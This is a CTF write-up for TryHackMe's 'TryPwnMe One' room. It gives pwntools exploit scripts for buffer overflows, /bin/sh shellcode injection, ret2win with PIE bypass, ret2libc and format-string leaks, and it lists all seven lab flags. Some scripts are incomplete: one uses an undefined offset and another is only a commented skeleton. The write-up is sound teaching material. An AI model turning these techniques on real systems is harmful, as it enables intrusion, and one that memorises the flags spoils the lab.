---
tags:
  - CTF
  - TryHackMe
  - writeup
  - binary-exploitation
  - buffer-overflow
  - shellcode
  - ret2win
  - ret2libc
  - format-string
  - aslr-bypass
  - pie-bypass
  - pwntools
  - gdb
difficulty: Medium
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag1: "THM{Oooooooooooooovvvvverrrflloowwwwww}"
  flag2: "THM{why_just_the_A_have_all_theFun?}"
  flag3: "THM{Tr1Execm3_with_s0m3_sh3llc0de_w00t}"
  flag4: "THM{a_r3t_to_w1n_by_thm}"
  flag5: "THM{Th1s_R4ndom_acc3ss_m3mories_tututut_byp4ssed}"
  flag6: "THM{YAY_You_r3t_t0_libc_well_d0n3}"
  flag7: "THM{l3arn1ng_f0rm4t_str1ngs_awes0m3}"
---

# TryPwnMe One — TryHackMe

---

## Summary

A progressive binary exploitation room with seven challenges of increasing difficulty, covering the fundamental pwn techniques: variable overwrite via buffer overflow, adjacent buffer overflow, shellcode injection, ret2win, ret2win with ASLR/PIE bypass, ret2libc, and format string exploitation. Each challenge introduces a new concept while building on the previous ones. Tools used throughout: GDB (with GEF), pwntools, Ghidra, and checksec.

---

## Flags

| Challenge | Technique | Flag |
|-----------|-----------|------|
| TryOverflowMe 1 | Variable overwrite (BOF) | `THM{Oooooooooooooovvvvverrrflloowwwwww}` |
| TryOverflowMe 2 | Adjacent buffer overflow | `THM{why_just_the_A_have_all_theFun?}` |
| TryExecMe | Shellcode injection | `THM{Tr1Execm3_with_s0m3_sh3llc0de_w00t}` |
| TryRetMe 1 | ret2win | `THM{a_r3t_to_w1n_by_thm}` |
| TryRetMe 2 | ret2win + ASLR bypass | `THM{Th1s_R4ndom_acc3ss_m3mories_tututut_byp4ssed}` |
| TryRetMe 3 | ret2libc | `THM{YAY_You_r3t_t0_libc_well_d0n3}` |
| NotSpecified | Format string | `THM{l3arn1ng_f0rm4t_str1ngs_awes0m3}` |

---

## Challenge 1 — TryOverflowMe 1: Variable Overwrite

The program checks `if (admin)` to print the flag, but `admin` is initialized to 0. The `buf` buffer (16 bytes) is read via `gets()` with no bounds checking. Since `admin` sits adjacent to `buf` on the stack, overflowing `buf` overwrites `admin` to a non-zero value.

```python
from pwn import *
p = remote("<TARGET_IP>", 9001)
payload = b'A' * 16 + p32(1) * 32  # overflow buf, overwrite admin
p.sendline(payload)
p.interactive()
```

**Key concept:** Overwriting adjacent stack variables via buffer overflow. The simplest possible BOF.

---

## Challenge 2 — TryOverflowMe 2: Adjacent Buffer Overflow

Similar to Challenge 1, but now the correct username (`bytereaper`) and password (`5up3rP4zz123Byte`) are checked via `strcmp()`. The password prompt is commented out, but `strcmp(password, ...)` still runs. Overflow the username buffer to write the correct password into the adjacent password variable.

```python
from pwn import *
p = remote("<TARGET_IP>", 9002)
payload = b"bytereaper\x00" + b"A" * 93 + b"5up3rP4zz123Byte"
p.sendline(payload)
p.interactive()
```

**Key concept:** Null byte injection to terminate `strcmp()` for username, then padding to reach the password variable's stack position.

---

## Challenge 3 — TryExecMe: Shellcode Injection

The binary reads 128 bytes into a buffer and executes it as a function pointer: `((void(*)())buf)()`. NX is disabled, so the stack is executable. Inject shellcode that spawns `/bin/sh`.

```python
from pwn import *
p = remote("<TARGET_IP>", 9003)
context.arch = 'amd64'
shellcode = asm(shellcraft.amd64.linux.sh())
p.recvuntil(b'Give me your shell, and I will execute it:')
p.sendline(shellcode)
p.interactive()
```

**Key concept:** Direct shellcode execution when NX is disabled. `pwntools` shellcraft generates the shellcode automatically.

---

## Challenge 4 — TryRetMe 1: ret2win

A `win()` function exists but is never called. The program reads 512 bytes into a 32-byte buffer, allowing a buffer overflow to overwrite the return address. Redirect execution to `win()`.

```python
from pwn import *
e = ELF('./tryretme1')
p = remote("<TARGET_IP>", 9004)
offset = 40  # padding to reach return address
payload = b'A' * offset + p64(e.sym['win'])
p.sendline(payload)
p.interactive()
```

**Key concept:** Classic ret2win. Overwrite saved return address on the stack to redirect execution to an existing function. May need a `ret` gadget for stack alignment.

---

## Challenge 5 — TryRetMe 2: ret2win + ASLR/PIE Bypass

Same concept as Challenge 4, but PIE is enabled (addresses randomized). The program leaks the address of `vuln()`, which allows calculating the base address and the absolute address of `win()`.

```python
from pwn import *
e = ELF('./tryretme2')
p = remote("<TARGET_IP>", 9005)
# Parse leaked vuln() address from program output
p.recvuntil(b'...')  # adjust based on output format
leaked_addr = int(p.recvline().strip(), 16)
base = leaked_addr - e.sym['vuln']
win_addr = base + e.sym['win']
payload = b'A' * offset + p64(win_addr)
p.sendline(payload)
p.interactive()
```

**Key concept:** PIE bypass via leaked address. Calculate base address: `base = leaked_function_addr - function_offset`. All other addresses: `target = base + target_offset`.

---

## Challenge 6 — TryRetMe 3: ret2libc

No `win()` function exists. Use ret2libc to call `system("/bin/sh")` from the C standard library. Combine ret2plt to leak libc addresses and calculate the runtime address of `system()` and the `/bin/sh` string.

```python
from pwn import *
e = ELF('./tryretme3')
libc = ELF('./libc.so.6')
p = remote("<TARGET_IP>", 9006)
# Stage 1: Leak libc address via puts@plt
# Stage 2: Calculate system() and /bin/sh addresses
# Stage 3: Call system("/bin/sh")
# ... (full ROP chain with pwntools)
p.interactive()
```

**Key concept:** When no useful function exists in the binary, reuse libc functions (system, execve) via ROP. Leak a libc address first, calculate offsets, then build the ROP chain.

---

## Challenge 7 — NotSpecified: Format String

User input is passed directly to `printf(username)` without a format specifier. Use format specifiers (`%p`, `%x`, `%s`) to leak stack values, including the flag stored in memory.

```
Username: %p %p %p %p %p %p %p %s
```

**Key concept:** Same vulnerability as Flag Vault 2. `printf(user_input)` without a format string allows arbitrary stack reads (and writes via `%n`).

---

## Attack Chain Summary

```
Challenge 1: gets() overflow → overwrite admin variable → flag
Challenge 2: gets() overflow → null byte + padding → overwrite password → flag
Challenge 3: read() into executable buffer → inject shellcode → shell → flag
Challenge 4: read() overflow → overwrite RIP → ret2win() → flag
Challenge 5: read() overflow + PIE → leaked address → calculate base → ret2win → flag
Challenge 6: read() overflow + NX + ASLR → ret2plt leak → ret2libc → system("/bin/sh") → flag
Challenge 7: printf(username) → format string → stack leak → flag
```

---

## Key Concepts

**Progressive Exploit Development**

Each challenge adds a new protection or removes a convenient function, forcing increasingly sophisticated techniques: variable overwrite → shellcode injection → return address hijacking → ASLR bypass → full ROP chain → format strings. This mirrors real-world binary hardening where each mitigation (NX, ASLR, PIE, stack canaries) addresses a specific attack but can be bypassed when combined with information leaks.

**ret2win vs ret2libc vs ret2shellcode**

Three fundamental return-oriented attack strategies: **ret2win** redirects to an existing useful function in the binary. **ret2shellcode** jumps to attacker-injected code (requires executable stack). **ret2libc** chains calls to library functions like `system()` when no useful binary function exists and the stack isn't executable. Each technique has prerequisites and bypass requirements.

**ASLR/PIE Bypass via Information Leaks**

ASLR randomizes library addresses; PIE randomizes binary addresses. Both are defeated by leaking any single address from the target's address space, then calculating all other addresses using known offsets from the ELF symbol table. Common leak sources: program output that prints addresses, format string vulnerabilities, partial overwrites, and side-channel attacks.

**pwntools as the Essential Binary Exploitation Framework**

Every challenge in this room is solvable with pwntools. Key features: `remote()`/`process()` for connecting to targets, `ELF()` for parsing binaries, `p64()`/`p32()` for packing addresses, `cyclic()` for offset finding, `shellcraft` for shellcode generation, `ROP()` for automatic gadget finding, and `asm()` for assembling instructions. Mastering pwntools is equivalent to mastering binary exploitation tooling.

---

## Lessons Learned

1. **Binary exploitation follows a progression: each mitigation has a known bypass.** NX blocks shellcode → use ret2libc. PIE blocks hardcoded addresses → leak an address. Stack canaries block overflows → leak the canary via format strings. Understanding the mitigation-bypass ladder is the foundation of exploit development.

2. **gets() is responsible for more CTF vulnerabilities than any other function.** It accepts unlimited input with no bounds checking, making buffer overflow trivial. It was removed from the C11 standard for this reason. Any binary using `gets()` is exploitable.

3. **Stack alignment matters in x86-64 exploitation.** The System V AMD64 ABI requires 16-byte stack alignment before `call` instructions. If your exploit segfaults despite a correct return address, insert a `ret` gadget before the target address to fix alignment.

4. **Format strings and buffer overflows are complementary skills.** Format strings leak information (addresses, canaries, data). Buffer overflows hijack control flow. Many real exploits chain both: format string to leak, then buffer overflow to exploit.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `checksec` | Binary protection analysis |
| GDB + GEF | Dynamic analysis, offset calculation, register inspection |
| Ghidra | Static analysis / decompilation |
| `pwntools` | Exploit development (remote, ELF, shellcraft, ROP, asm) |
| `cyclic` | Buffer overflow offset finding |

---

*TryHackMe — TryPwnMe One | Pwned*
